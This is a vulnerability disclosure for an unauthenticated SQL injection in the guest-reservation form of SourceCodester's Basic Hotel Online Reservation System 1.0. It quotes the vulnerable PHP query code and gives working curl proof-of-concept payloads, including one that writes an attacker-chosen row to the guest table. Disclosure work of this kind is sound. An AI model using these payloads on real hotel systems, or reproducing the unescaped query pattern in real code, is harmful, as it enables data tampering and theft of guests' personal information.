# SourceCodester Basic Hotel Online Reservation System 1.0 — Unauthenticated SQL Injection in add_query_reserve.php

## Product
- **Product:** Basic Hotel Online Reservation System (HOR)
- **Vendor:** SourceCodester (author: janobe)
- **Version:** 1.0
- **Download:** https://www.sourcecodester.com/ (Basic Hotel Online Reservation System using PHP)

## Vulnerability
- **Type:** SQL Injection (CWE-89) — write-capable (INSERT) and read (SELECT)
- **Authentication required:** No (public guest-reservation flow)
- **Affected file:** `add_query_reserve.php` (lines 10–11), included by `add_reserve.php`
- **Affected parameters:** `firstname`, `middlename`, `lastname`, `address`, `contactno`
- **Endpoint:** `POST /HOR/add_reserve.php?room_id=<valid_id>` with `add_guest=1`

The guest-detail parameters are taken directly from `$_POST` and concatenated into INSERT and SELECT queries without escaping or parameterization:

```php
$conn->query("INSERT INTO `guest` (firstname, middlename, lastname, address, contactno)
              VALUES('$firstname', '$middlename', '$lastname', '$address', '$contactno')") or die(mysqli_error());
$query = $conn->query("SELECT * FROM `guest` WHERE `firstname` = '$firstname'
              && `lastname` = '$lastname' && `contactno` = '$contactno'") or die(mysqli_error());
```

## Proof of Concept
Tested on a local deployment (PHP 7.4 + MariaDB 10.6) at `http://127.0.0.1:8081/HOR/`.

**Injection break** — a single quote in `firstname` raises a MySQL error at `add_query_reserve.php:10`:
```bash
curl -s "http://127.0.0.1:8081/HOR/add_reserve.php?room_id=1" \
  --data-urlencode "firstname=John'" --data-urlencode "middlename=B" \
  --data-urlencode "lastname=Doe" --data-urlencode "address=X" \
  --data-urlencode "contactno=123" --data-urlencode "date=2030-01-01" --data "add_guest=1"
```

**Controlled write injection** — balance the VALUES() list and append an attacker-chosen row:
```bash
curl -s "http://127.0.0.1:8081/HOR/add_reserve.php?room_id=1" \
  --data-urlencode "firstname=Z" --data-urlencode "middlename=Z" \
  --data-urlencode "lastname=Z" --data-urlencode "address=Z" \
  --data-urlencode "contactno=999'),('INJECTED_PoC','x','x','x','0xDEAD')-- -" \
  --data-urlencode "date=2030-01-01" --data "add_guest=1"
```
Result: a fully attacker-controlled row (`firstname='INJECTED_PoC'`, `contactno='0xDEAD'`) is written to the `guest` table, proving write-capable SQL injection.

## Impact
An unauthenticated remote attacker can inject arbitrary SQL through the public reservation form — writing attacker-controlled rows (demonstrated) and extracting arbitrary database contents via boolean/subquery techniques. No authentication is required.

## CVSS 3.1
9.8 (Critical) — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

## Discoverer
Shamsiddin Yuldashev
